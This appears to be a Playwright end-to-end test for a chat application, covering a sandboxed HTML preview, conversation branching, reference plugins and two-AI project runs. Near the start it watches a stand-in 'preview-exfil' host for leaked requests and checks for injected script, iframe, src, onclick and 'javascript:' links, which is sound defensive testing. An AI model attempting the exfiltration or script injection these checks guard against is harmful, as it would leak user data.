    await editPreview.getByRole('button',{name:'Preview HTML',exact:true}).click();
    const iframe = editPreview.locator('iframe');
    assert.equal(await iframe.getAttribute('sandbox'),'');
    const rendered = page.frameLocator('iframe[title="Isolated project preview"]');
    await rendered.getByRole('heading',{name:'Preview fixture'}).waitFor();
    assert.equal(await rendered.getByRole('heading',{name:'Preview fixture'}).evaluate(el=>getComputedStyle(el).color),'rgb(17, 34, 51)');
    const previewSummary = rendered.locator('details > summary').filter({hasText:'Open details'});
    const nativeDetails = rendered.locator('details');
    // Scroll inside the isolated document, then send a real top-level pointer
    // event at its rendered coordinates. Playwright's locator scrolling can
    // time out on an iframe whose dimensions are being updated by layout.
    await previewSummary.evaluate(el=>el.scrollIntoView({block:'center',inline:'nearest',behavior:'instant'}));
    const previewSummaryBox = await previewSummary.boundingBox();
    assert.ok(previewSummaryBox && previewSummaryBox.width > 0 && previewSummaryBox.height > 0,
      'The isolated preview summary must have a rendered pointer target.');
    assert.equal(await nativeDetails.evaluate(el=>el.open),false);
    // This remains a physical pointer interaction, not HTMLElement.click().
    await page.mouse.click(previewSummaryBox.x + 12, previewSummaryBox.y + 8);
    await rendered.getByText('Native interaction',{exact:true}).waitFor();
    assert.equal(await nativeDetails.evaluate(el=>el.open),true);
    await previewSummary.focus();
    await previewSummary.press('Enter');
    assert.equal(await nativeDetails.evaluate(el=>el.open),false);
    await previewSummary.press('Enter');
    assert.equal(await nativeDetails.evaluate(el=>el.open),true);
    await rendered.getByRole('checkbox',{name:'Toggle'}).check();
    assert.equal(await rendered.getByRole('checkbox',{name:'Toggle'}).isChecked(),true);
    assert.equal(await rendered.locator('script, iframe, img, form, [href], [src], [onclick], meta[http-equiv="refresh"]').count(),0);
    assert.equal(await rendered.locator('button').getAttribute('type'),'button');
    assert.equal(leakedRequests,0);
    assert.equal(await page.evaluate(()=>document.querySelector('iframe[title="Isolated project preview"]').contentDocument),null);
    await editPreview.getByRole('button',{name:'View source',exact:true}).click();
    assert.match(await editPreview.locator('pre').textContent(),/Preview fixture/);
    await page.unroute('https://preview-exfil.invalid/**',detectLeak);

    await page.getByRole('link', { name: 'Open project chat' }).click();
    await page.getByRole('heading', { name: 'Fixture workspace', exact: true }).waitFor();
    await plugins.click();
    await picker.getByRole('button', { name: /regular chat/i }).click();
    await sendText(ideaPrompt);
    await page.getByText('A community garden app can serve different needs.', { exact: true }).waitFor();
    const chatDirectionButtons = page.getByRole('region', { name: 'Choose a direction', exact: true });
    await chatDirectionButtons.waitFor();
    assert.deepEqual(await chatDirectionButtons.getByRole('button').evaluateAll((nodes) => nodes.map((node) => node.getAttribute('aria-label'))),
      ['Create Plot planner', 'Create Harvest exchange', 'Create Beginner coach']);
    assert.equal(await page.getByText(/CHATOTL_DIRECTIONS_/).count(), 0, 'Directions markup should stay out of the transcript.');
    const ideaChat = conversations.find(({ id }) => messages.some((message) =>
      message.conversation_id === id && message.content === ideaPrompt));
    assert.ok(ideaChat);
    const ideaReply = messages.find(({ conversation_id, content }) =>
      conversation_id === ideaChat.id && content === 'A community garden app can serve different needs.');
    assert.ok(ideaReply);
    const conversationCount = conversations.length;
    const invalidDirection = await page.request.post(appOrigin + '/api/chat/branch', {
      data: { conversationId: ideaChat.id, messageId: ideaReply.id, directionIndex: 3 },
    });
    assert.equal(invalidDirection.status(), 400);
    assert.equal(conversations.length, conversationCount);
    await sendText(laterChatMessage);
    await page.getByText('A saved fixture reply.', { exact: true }).waitFor();
    await page.reload();
    await chatDirectionButtons.waitFor();
    await composer.fill('An unsent thought');
    await chatDirectionButtons.getByRole('button', { name: 'Create Harvest exchange', exact: true }).click();
    await page.getByText(chosenChatPrompt, { exact: true }).waitFor();
    await page.getByText('Created a draft for the harvest exchange.', { exact: true }).waitFor();
    await page.getByRole('heading', { name: 'Idea: Harvest exchange', exact: true }).waitFor();
    assert.equal(await composer.inputValue(), 'An unsent thought');
    const nextDirections = page.getByRole('region', { name: 'Choose what to build next', exact: true });
    await nextDirections.waitFor();
    assert.deepEqual(await nextDirections.getByRole('button').evaluateAll((nodes) => nodes.map((node) => node.getAttribute('aria-label'))),
      nextHarvestDirections.map(({ title }) => 'Create ' + title));
    await nextDirections.getByRole('button', { name: 'Create Seasonal listings', exact: true }).click();
    await page.getByText(seasonalReply, { exact: true }).waitFor();
    await page.getByRole('heading', { name: 'Idea: Seasonal listings', exact: true }).waitFor();
    await nextDirections.waitFor();
    assert.deepEqual(await nextDirections.getByRole('button').evaluateAll((nodes) => nodes.map((node) => node.getAttribute('aria-label'))),
      nextSeasonalDirections.map(({ title }) => 'Create ' + title));
    assert.equal(await composer.inputValue(), 'An unsent thought');

    const season = conversations.find(({ title }) => title === 'Idea: Seasonal listings');
    const harvestChat = conversations.find(({ title }) => title === 'Idea: Harvest exchange');
    assert.ok(season && harvestChat);
    const savedSeasonalReply = messages.find(({ conversation_id, content }) =>
      conversation_id === season.id && content === seasonalReply);
    assert.ok(savedSeasonalReply, 'The reviewed idea reply must be saved before reopening the chat.');
    assert.deepEqual(savedSeasonalReply.metadata?.idea_directions, nextSeasonalDirections);

    await page.reload();
    if (viewport.width < 768) await page.getByRole('button', { name: 'Open conversations' }).click();
    const seasonalHistoryResponse = page.waitForResponse((response) => {
      const url = new URL(response.url());
      return url.pathname === '/rest/v1/messages' && url.searchParams.get('conversation_id') === 'eq.' + season.id &&
        response.request().method() === 'GET';
    });
    const [seasonalHistory] = await Promise.all([
      seasonalHistoryResponse,
      page.getByRole('button', { name: 'Idea: Seasonal listings', exact: true }).click(),
    ]);
    assert.equal(seasonalHistory.status(), 200);
    const persistedHistory = await seasonalHistory.json();
    assert.ok(persistedHistory.some(({ id }) => id === savedSeasonalReply.id),
      'The history response must include the saved idea reply.');
    await page.getByRole('heading', { name: 'Idea: Seasonal listings', exact: true }).waitFor();
    await nextDirections.getByRole('button', { name: 'Create Availability filters', exact: true }).waitFor();
    const harvestReply = messages.find(({ conversation_id, content }) =>
      conversation_id === harvestChat.id && content === 'Created a draft for the harvest exchange.');
    assert.ok(harvestReply);
    const savedSelection = messages.find(({ conversation_id, content }) =>
      conversation_id === season.id && content === seasonalPrompt);
    assert.deepEqual(savedSelection?.metadata?.idea_source, { conversationId: harvestChat.id, replyId: harvestReply.id });

    await composer.fill('Keep these notes while exploring.');
    const previousOptions = page.getByRole('button', { name: 'Previous idea options', exact: true });
    unavailableIdeaReplyId = harvestReply.id;
    await previousOptions.click();
    await page.getByText('The previous idea options are no longer available.', { exact: true }).waitFor();
    await page.getByRole('heading', { name: 'Idea: Seasonal listings', exact: true }).waitFor();
    await page.getByText(seasonalReply, { exact: true }).waitFor();
    assert.equal(await composer.inputValue(), 'Keep these notes while exploring.');

    unavailableIdeaReplyId = null;
    await previousOptions.click();
    await page.getByRole('heading', { name: 'Idea: Harvest exchange', exact: true }).waitFor();
    await page.waitForFunction((id) => document.activeElement?.id === 'chat-ideas-' + id, harvestReply.id);
    assert.equal(await nextDirections.getByRole('button', { name: 'Create Pickup reminders', exact: true }).count(), 1);
    assert.equal(await composer.inputValue(), '', 'A different conversation must not inherit the seasonal-listing draft.');
    await previousOptions.click();
    await page.getByText(laterChatMessage, { exact: true }).waitFor();
    await page.waitForFunction((id) => document.activeElement?.id === 'chat-ideas-' + id, ideaReply.id);
    assert.equal(await previousOptions.count(), 0);
    assert.equal(await composer.inputValue(), '', 'The original conversation must keep its own separate draft.');

    const openIdeaConversation = async title => {
      if (viewport.width < 768) await page.getByRole('button', { name: 'Open conversations', exact: true }).click();
      await page.getByRole('button', { name: title, exact: true }).click();
      await page.getByRole('heading', { name: title, exact: true }).waitFor();
    };
    await openIdeaConversation('Idea: Seasonal listings');
    assert.equal(await composer.inputValue(), 'Keep these notes while exploring.', 'The draft must be restored when returning to its owning conversation.');
    await openIdeaConversation(ideaChat.title);
    assert.equal(await composer.inputValue(), '');
    assert.equal(await page.getByText(chosenChatPrompt, { exact: true }).count(), 0);
    await chatDirectionButtons.getByRole('button', { name: 'Create Plot planner', exact: true }).click();
    await page.getByText('Created a draft for the plot planner.', { exact: true }).waitFor();
    await page.getByRole('heading', { name: 'Idea: Plot planner', exact: true }).waitFor();

    const harvest = conversations.find(({ title }) => title === 'Idea: Harvest exchange');
    const planner = conversations.find(({ title }) => title === 'Idea: Plot planner');
    assert.ok(harvest && planner && harvest.id !== planner.id);
    assert.ok(messages.some(({ conversation_id, content }) => conversation_id === harvest.id && content === chosenChatPrompt));
    assert.ok(messages.some(({ conversation_id, content }) => conversation_id === planner.id && content === secondChatPrompt));
    assert.ok(messages.some(({ conversation_id, content }) => conversation_id === ideaChat.id && content === laterChatMessage));
    assert.ok(messages.every(({ conversation_id, content }) => conversation_id !== ideaChat.id ||
      (content !== chosenChatPrompt && content !== secondChatPrompt)));

    const chooseReference = async (name) => {
      await plugins.click();
      await picker.getByRole('button', { name, exact: false }).click();
    };

    await chooseReference('Wikipedia');
    await page.getByRole('textbox', { name: 'Wikipedia topic', exact: true }).fill('Toronto');
    await sendText('Summarize the Wikipedia fixture');
    await page.getByText('Wikipedia fixture answer [1].', { exact: true }).waitFor();
    const wikiCitation = page.getByRole('list', { name: 'Wikipedia sources', exact: true }).getByRole('link', { name: 'Toronto' });
    assert.equal(await wikiCitation.getAttribute('href'), 'https://en.wikipedia.org/?curid=30075');

    await chooseReference('GitHub');
    const repoTarget = page.getByRole('textbox', { name: 'Public GitHub repository', exact: true });
    await repoTarget.fill('https://example.test/vercel/next.js');
    await sendText('Explain the GitHub fixture');
    await page.getByText('Enter a public repository as owner/repo or a GitHub repository URL.', { exact: true }).waitFor();
    assert.equal(await composer.inputValue(), 'Explain the GitHub fixture');
    await repoTarget.fill('https://github.com/vercel/next.js');
    await send.click();
    await page.getByText('GitHub fixture answer [1].', { exact: true }).waitFor();
    const githubCitation = page.getByRole('list', { name: 'GitHub sources', exact: true }).getByRole('link', { name: 'vercel/next.js on GitHub' });
    assert.equal(await githubCitation.getAttribute('href'), 'https://github.com/vercel/next.js');

    await chooseReference('Currency Converter');
    await page.getByRole('textbox', { name: 'Currency conversion', exact: true }).fill('100 USD to CAD');
    await sendText('Show the converted amount and date');
    await page.getByText('100 USD equals 137.5 CAD at the published December 3 rate [1].', { exact: true }).waitFor();
    const currencyCitation = page.getByRole('list', { name: 'Currency Converter sources', exact: true })
      .getByRole('link', { name: 'Frankfurter USD/CAD rate · 2026-12-03' });
    assert.equal(await currencyCitation.getAttribute('href'), 'https://api.frankfurter.dev/v2/rates?base=USD&quotes=CAD');

    await page.getByRole('heading', { name: 'Idea: Plot planner', exact: true }).waitFor();
    await page.getByRole('button', { name: 'Stop reply', exact: true }).waitFor({ state: 'hidden' });
    assert.ok(messages.some(({ conversation_id, role, content, metadata }) =>
      conversation_id === planner.id && role === 'assistant' && content.includes('137.5 CAD') && metadata),
      'The fixture must have persisted the cited currency reply before reload.');
    // Hold the startup workspace lookup until the user's explicit chat selection completes.
    // This reproduces the race without depending on runner timing.
    let releaseStartupWorkspace;
    let startupWorkspaceRequested;
    const startupWorkspaceGate = new Promise(resolve => { releaseStartupWorkspace = resolve; });
    const startupWorkspaceSeen = new Promise(resolve => { startupWorkspaceRequested = resolve; });
    const startupConversation = new URL(page.url()).searchParams.get('workspaceChat');
    assert.ok(startupConversation, 'The fixture must exercise a workspace deep link.');
    const startupRoute = `**/api/workspaces?conversation=${startupConversation}`;
    const holdStartup = async route => {
      startupWorkspaceRequested();
      await startupWorkspaceGate;
      await route.continue();
    };
    await page.route(startupRoute, holdStartup);
    await page.reload();
    await startupWorkspaceSeen;
    if (viewport.width < 768) await page.getByRole('button', { name: 'Open conversations' }).click();
    const historyLoaded = page.waitForResponse(response => {
      const url = new URL(response.url());
      return url.pathname.endsWith('/rest/v1/messages') &&
        url.searchParams.get('conversation_id') === 'eq.' + planner.id && response.ok();
    });
    await page.getByRole('button', { name: 'Idea: Plot planner', exact: true }).click();
    await historyLoaded;
    try {
      await page.getByRole('heading', { name: 'Idea: Plot planner', exact: true }).waitFor();
      const startupResponse = page.waitForResponse(response => {
        const url = new URL(response.url());
        return url.pathname === '/api/workspaces' && url.searchParams.get('conversation') === startupConversation;
      });
      releaseStartupWorkspace();
      await startupResponse;
      await page.unroute(startupRoute, holdStartup);
      // Let the completed lookup and its promise continuation settle before asserting.
      await page.waitForFunction(() => document.querySelector('h1')?.textContent === 'Idea: Plot planner');
      await page.getByRole('heading', { name: 'Idea: Plot planner', exact: true }).waitFor();
    } catch (error) {
      // Keep the original assertion and capture useful, fixture-only diagnostics if it recurs.
      console.error('Conversation reload fixture diagnostics:', JSON.stringify({
        heading: await page.locator('h1').allTextContents(),
        alerts: await page.getByRole('alert').allTextContents(),
        url: page.url(),
        selectedTitle: planner.title,
      }));
      throw error;
    } finally {
      releaseStartupWorkspace();
      await page.unroute(startupRoute, holdStartup);
    }
    await currencyCitation.waitFor();
    await githubCitation.waitFor();
    await wikiCitation.waitFor();
    assert.equal(await page.getByRole('textbox', { name: 'Currency conversion', exact: true }).count(), 0);

    await sendText(exactOutputPrompt);
    const exactOutput = page.getByText('{"name":"Book Swap Sunday"}', { exact: true });
    const exactReply = exactOutput.locator('..');
    await exactReply.getByRole('button', { name: 'Copy reply', exact: true }).waitFor();
    await sendText('Show formatted fixture');
    const formatted = page.getByRole('heading', { name: 'Formatted fixture', exact: true }).locator('..');
    await formatted.getByRole('button', { name: 'Copy code', exact: true }).waitFor();
    assert.equal(await formatted.locator('pre code').textContent(), 'const answer = 42;');
    assert.equal(await formatted.locator('strong').first().textContent(), 'Important');
    const table = formatted.getByRole('table');
    await table.getByRole('columnheader', { name: 'Item', exact: true }).waitFor();
    assert.equal(await table.getByRole('cell', { name: 'Ready', exact: true }).locator('strong').textContent(), 'Ready');
    assert.equal(await table.getByRole('columnheader', { name: 'Qty', exact: true }).evaluate(el => getComputedStyle(el).textAlign), 'right');
    const tableRegion = formatted.getByRole('region', { name: 'Response table' });
    assert.equal(await tableRegion.getAttribute('tabindex'), '0');
    if (viewport.width < 768) assert.ok(await tableRegion.evaluate(el => el.scrollWidth > el.clientWidth), 'Wide tables must scroll locally.');
    assert.equal(await formatted.getByRole('link', {name:'Safe documentation'}).getAttribute('href'), 'https://example.com/docs');
    assert.equal(await formatted.locator('a[href^="javascript:"], img').count(), 0);
    await formatted.getByRole('button', { name: 'Copy code', exact: true }).click();
    assert.equal(await page.evaluate(() => navigator.clipboard.readText()), 'const answer = 42;');
    assert.equal(await page.evaluate(() => document.documentElement.scrollWidth > document.documentElement.clientWidth), false);
    const messageViewport = page.getByRole('region', { name: 'Conversation messages', exact: true });
    const jumpLatest = page.getByRole('button', { name: 'Jump to latest message', exact: true });
    await messageViewport.evaluate(el => { el.scrollTop = 0; });
    await jumpLatest.waitFor();
    assert.equal(await messageViewport.evaluate(el => el.scrollTop), 0);
    await jumpLatest.click();
    await jumpLatest.waitFor({state:'hidden'});
    assert.ok(await messageViewport.evaluate(el => el.scrollHeight - el.clientHeight - el.scrollTop <= 2));
    assert.equal(await messageViewport.evaluate(el => el === document.activeElement), true);
    console.log('Transcript jump and keyboard focus passed at ' + viewport.width + 'px.');
    {
      if (viewport.width < 768) await page.getByRole('button',{name:'Open conversations',exact:true}).click();
      const historySearch = page.getByRole('textbox',{name:'Search conversations',exact:true});
      await historySearch.fill('no matching history fixture');
      await page.getByText('No matching conversations.',{exact:true}).waitFor();
      await page.getByRole('button',{name:'Clear conversation search',exact:true}).click();
      assert.equal(await historySearch.inputValue(),'');
      assert.equal(await historySearch.evaluate(el=>el===document.activeElement),true);
      await page.getByRole('region',{name:'Today',exact:true}).waitFor();
      if (viewport.width < 768) await page.getByRole('button',{name:'Dismiss conversations',exact:true}).click();
      console.log('Chromium history groups and search recovery passed at '+viewport.width+'px.');
    }
    console.log('Safe reply Markdown, code copy and overflow passed at ' + viewport.width + 'px.');
    assert.equal(await exactReply.getByRole('region', { name: 'Choose a direction', exact: true }).count(), 0);

    await page.goto(appOrigin + '/settings');
    await ideaButtons.uncheck();
    await savePreferences.click();
    await savedPreferences.waitFor();
    assert.equal(chatIdeaButtons, false);
    await page.reload();
    await page.locator('#personal-instructions:enabled').waitFor();
    assert.equal(await ideaButtons.isChecked(), false);
    assert.equal(await instructions.inputValue(), fixtureInstructions);
    await page.getByRole('link', { name: /back to chat/i }).click();
    await page.waitForURL(appOrigin + '/chat');
    await sendText(ideasOffPrompt);
    const plainReply = page.getByText(ideasOffReply, { exact: true }).locator('..');
    await plainReply.getByRole('button', { name: 'Copy reply', exact: true }).waitFor();
    assert.equal(await plainReply.getByRole('region', { name: 'Choose a direction', exact: true }).count(), 0);
    const savedIdeaReply = messages.find(({ content }) => content === ideasOffReply);
    assert.ok(savedIdeaReply);
    assert.equal(savedIdeaReply.metadata?.idea_directions, undefined);

    const nonStreamReply = await page.request.post(appOrigin + '/api/chat', {
      data: { conversationId: savedIdeaReply.conversation_id, messages: [{ role: 'user', content: ideasOffPrompt }] },
    });
    assert.equal(nonStreamReply.status(), 200);
    const { message: plainMessage } = await nonStreamReply.json();
    assert.equal(plainMessage.content, ideasOffReply);
    assert.equal(plainMessage.metadata?.idea_directions, undefined);

    chatIdeaButtonsColumn = false;
    await page.goto(appOrigin + '/settings');
    await page.getByText('The idea button setting is temporarily unavailable.', { exact: true }).waitFor();
    assert.equal(await ideaButtons.isDisabled(), true);
    assert.equal(await instructions.inputValue(), fixtureInstructions);
    await instructions.fill(legacyInstructions);
    await savePreferences.click();
    await savedPreferences.waitFor();
    assert.equal(personalInstructions, legacyInstructions);
    assert.equal(chatIdeaButtons, false);
    await page.getByRole('link', { name: /back to chat/i }).click();
    await page.waitForURL(appOrigin + '/chat');
    await sendText(ideaPrompt);
    const defaultIdeaReply = page.getByText('A community garden app can serve different needs.', { exact: true }).locator('..');
    const defaultIdeaOptions = defaultIdeaReply.getByRole('region', { name: 'Choose a direction', exact: true });
    await defaultIdeaOptions.waitFor();
    assert.equal(await defaultIdeaOptions.getByRole('button').count(), 3);

    const overflow = await page.evaluate(() => document.documentElement.scrollWidth > window.innerWidth);
    assert.equal(overflow, false, 'Chat should fit the viewport.');

    await plugins.click();
    await picker.getByRole('button', { name: /build with two ais/i }).click();
    const teamBrief = page.getByRole('textbox', { name: 'Project brief', exact: true });
    const startTeam = page.getByRole('button', { name: 'Start two-AI run', exact: true });
    const goal = 'Create a seed swap guide';
    const beforeLaunch = workspaces.length;
    await teamBrief.fill(goal);
    await startTeam.click();
    await page.getByText('Could not save this workspace.', { exact: true }).waitFor();
    assert.equal(await teamBrief.inputValue(), goal);

    await startTeam.click();
    const queuedProject = workspaces.find(({ title }) => title === goal);
    assert.ok(queuedProject);
    await page.waitForURL(appOrigin + '/workspaces?project=' + queuedProject.id);
    await page.getByRole('heading', { name: goal, exact: true }).waitFor();
    await page.getByText('Builder is interpreting the idea', { exact: true }).waitFor();
    const stage = page.getByRole('list', { name: 'Project stages', exact: true }).locator('[aria-current=step]');
    assert.equal(await stage.textContent(), 'Plan');
    await page.getByText(/\d+ of \d+ attempts used · \d+ remaining/).waitFor();
    if (viewport.width < 768) {
      const projectPicker = page.getByLabel('Choose a project', { exact: true });
      await projectPicker.waitFor();
      assert.equal(await projectPicker.inputValue(), queuedProject.id);
    }
    await page.screenshot({ path: join(screenshotDir, `two-ai-progress-${viewport.width}.png`) });
    await page.getByText('Project settings', { exact: true }).waitFor();
    assert.equal(await page.getByLabel('Completion criteria', { exact: true }).isVisible(), false);
    assert.equal(workspaces.length, beforeLaunch + 1);
    assert.equal(workspaceRuns.filter(({ workspace_id }) => workspace_id === queuedProject.id).length, 1);
    assert.equal(teamLaunchRequests.length, 2);
    assert.equal(teamLaunchRequests[0], teamLaunchRequests[1]);
    await page.reload();
    await page.getByRole('heading', { name: goal, exact: true }).waitFor();

    const backgroundRun = workspaceRuns.find(({ workspace_id }) => workspace_id === queuedProject.id);
    assert.ok(backgroundRun);
    await page.getByRole('link', { name: /back to chat/i }).click();
    if (viewport.width < 768) await page.getByRole('button', { name: 'Open conversations' }).click();
    const overview = page.getByRole('region', { name: 'Two-AI projects', exact: true });
    const progressLink = overview.getByRole('link', { name: new RegExp(goal) });
    await progressLink.getByText('Builder is interpreting the idea · Waiting for the runner', { exact: true }).waitFor();
    assert.equal(await progressLink.getAttribute('href'), '/workspaces?project=' + queuedProject.id);

    const planNotes = ['interpret', 'suggest', 'propose', 'agree'].map((phase) => ({
      phase, status: 'ready', summary: 'Saved note for ' + phase, points: ['Build the seed swap guide'],
      checks: phase === 'agree' ? ['The guide has a checklist'] : [],
    }));
    backgroundRun.attempts = 1;
    backgroundRun.max_steps = 10;
    backgroundRun.planning = planNotes.slice(0, 1);
    await page.evaluate(() => window.dispatchEvent(new Event('focus')));
    await progressLink.getByText('Reviewer is suggesting an approach · Waiting for the runner', { exact: true }).waitFor();

    backgroundRun.attempts = 5;
    backgroundRun.planning = planNotes;
    backgroundRun.steps = [{
      summary: 'Wrote the first guide', artifact: 'Seed swap guide draft', nextStep: '',
      readyForReview: false, sources: [], agentReview: { status: 'pending' },
    }];
    await page.evaluate(() => window.dispatchEvent(new Event('focus')));
    await progressLink.getByText('Reviewer turn · Waiting for the runner', { exact: true }).waitFor();

    backgroundRun.steps[0].agentReview = { status: 'ready', summary: 'The guide meets the brief.', changes: [] };
    backgroundRun.steps[0].readyForReview = true;
    backgroundRun.state = 'review';
    await page.evaluate(() => window.dispatchEvent(new Event('focus')));
    await progressLink.getByText('Ready for your review', { exact: true }).waitFor();
    await progressLink.click();
    await page.getByRole('heading', { name: goal, exact: true }).waitFor();
    await page.getByRole('region', { name: 'AI reviewer', exact: true }).getByText('The guide meets the brief.').waitFor();
    await page.getByText('Continue this project', { exact: true }).waitFor();
    assert.equal(await page.getByLabel('What should change? (optional)', { exact: true }).isVisible(), false);
    await page.getByText('Project result', { exact: true }).waitFor();
    await page.getByRole('link', { name: 'Download ZIP', exact: true }).waitFor();
    await page.screenshot({ path: join(screenshotDir, `two-ai-result-${viewport.width}.png`) });
    await page.getByText('Continue this project', { exact: true }).click();
    await page.getByLabel('What should change? (optional)', { exact: true }).waitFor();
    await page.getByRole('button', { name: 'Continue with two AIs', exact: true }).waitFor();
    assert.equal(await page.getByRole('checkbox', { name: 'Have two AIs plan and build together', exact: true }).isVisible(), false);
    await page.getByText('Planning conversation', { exact: true }).click();
    await page.getByRole('heading', { name: 'Agreed plan', exact: true }).waitFor();
    await page.getByText('The guide has a checklist', { exact: true }).waitFor();

    await page.getByRole('button', { name: 'New project', exact: true }).click();
    await page.getByRole('heading', { name: 'Build with two AIs', exact: true }).waitFor();
    const prompt = page.getByRole('textbox', { name: 'What do you want to make?', exact: true });
    await prompt.waitFor();
    assert.equal(await page.getByRole('textbox').count(), 1);
    assert.equal(await page.getByRole('checkbox').count(), 0);
    const newGoal = 'Write a short guide for a community tool library';
    await prompt.fill(newGoal);
    await page.screenshot({ path: join(screenshotDir, `two-ai-launch-${viewport.width}.png`) });
    assert.equal(await page.evaluate(() => document.documentElement.scrollWidth > window.innerWidth), false);
    const launchButton = page.getByRole('button', { name: 'Start project', exact: true });
    const projectsBeforeStudioLaunch = workspaces.length;
    await launchButton.click();
    await page.getByText('Could not save this workspace.', { exact: true }).waitFor();
    assert.equal(await prompt.inputValue(), newGoal);
    await launchButton.click();
    await page.getByRole('heading', { name: newGoal, exact: true }).waitFor();
    const studioProject = workspaces.find(({ title }) => title === newGoal);
    assert.ok(studioProject);
    await page.waitForURL(appOrigin + '/workspaces?project=' + studioProject.id);
    assert.equal(workspaces.length, projectsBeforeStudioLaunch + 1);
    assert.equal(workspaceRuns.filter(({ workspace_id }) => workspace_id === studioProject.id).length, 1);
    assert.equal(teamLaunchRequests.at(-1), teamLaunchRequests.at(-2));
    assert.equal(await page.getByLabel('Completion criteria', { exact: true }).isVisible(), false);
    // The billing fixture navigates away from the workspace studio.
    await verifyProjectSearch(page);
    if (viewport.width === 1440) {
      subscription = null;
      await billing.verifyLifecycle(page, appOrigin, () => subscription);
    }
    await verifyConversationManagement(page, viewport);
    await verifyComposerLimit(page);
    assert.deepEqual(errors, []);
    console.log(`Signed-in chat passed at ${viewport.width}px: instructions, exact reply formats, idea button preferences with and without the migration, interrupted reply retry, uncertain reply saves, plugins, Wikipedia, GitHub and currency lookups, saved run plugin defaults, search, sources, branch, fusion, file grounding, image generation, workspaces, manual workspace step, DeepSeek background runs, project file review, required file review gating, exact step ZIP export, draft approval, independent chat direction branches, repeated development choices, previous idea navigation, chat launch and retry for two-AI runs, live two-AI progress in chat, workspace creation directions, saved-step continuation, delayed DeepSeek retry, ending an active run, saved file sources, and recovery.`);
    await context.close();
  }
} finally {
  try {
    await browser?.close();
  } finally {
    app.kill();
    fixture.closeAllConnections();
    fixture.close();
  }
}
